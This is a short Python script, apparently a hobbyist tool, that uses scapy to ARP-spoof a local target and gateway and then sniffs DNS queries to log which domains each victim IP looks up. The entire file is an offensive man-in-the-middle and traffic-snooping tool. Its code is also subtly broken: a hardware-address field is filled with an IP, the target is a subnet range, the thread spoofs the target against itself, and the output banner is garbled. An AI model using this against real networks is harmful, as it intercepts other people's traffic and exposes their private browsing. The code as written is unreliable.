import logging
from scapy.all import ARP , send , sniff
from scapy.layers.dns import DNS , DNSQR , IP 
import threading 
logging.getLogger("scapy.runtime").setLevel(logging.DEBUG)

def arp_spoof(target_ip,spoof_ip):
    packet = ARP(op=2,pdst=target_ip,hwdst=target_ip,psrc=spoof_ip)
    send(packet,verbose=False)
  
def dns_packet(packet):
    if packet.haslayer(DNS) and packet.getlayer(DNS).qr == 0:
        ip_src = packet[IP].src
        dns_query = packet[DNSQR].qname.decode()
        print(ip_src,dns_query)
def start_arp(target_ip,target_getway):
    while True:
        arp_spoof(target_ip,target_getway)
        arp_spoof(target_getway,target_ip)


target_ip = "192.168.100.32/24"
target_getway = "192.168.100.1"

threading.Thread(target=start_arp,args=(target_ip,target_ip),daemon=True).start()

print('[+] network connart:  mrrrr')
print("-"*40)
print(f"{'IP ADRESS':<15} \t {'DNS WT':<30}")
print("-"*40)
sniff(filter='udp port 53',prn=dns_packet,store=0)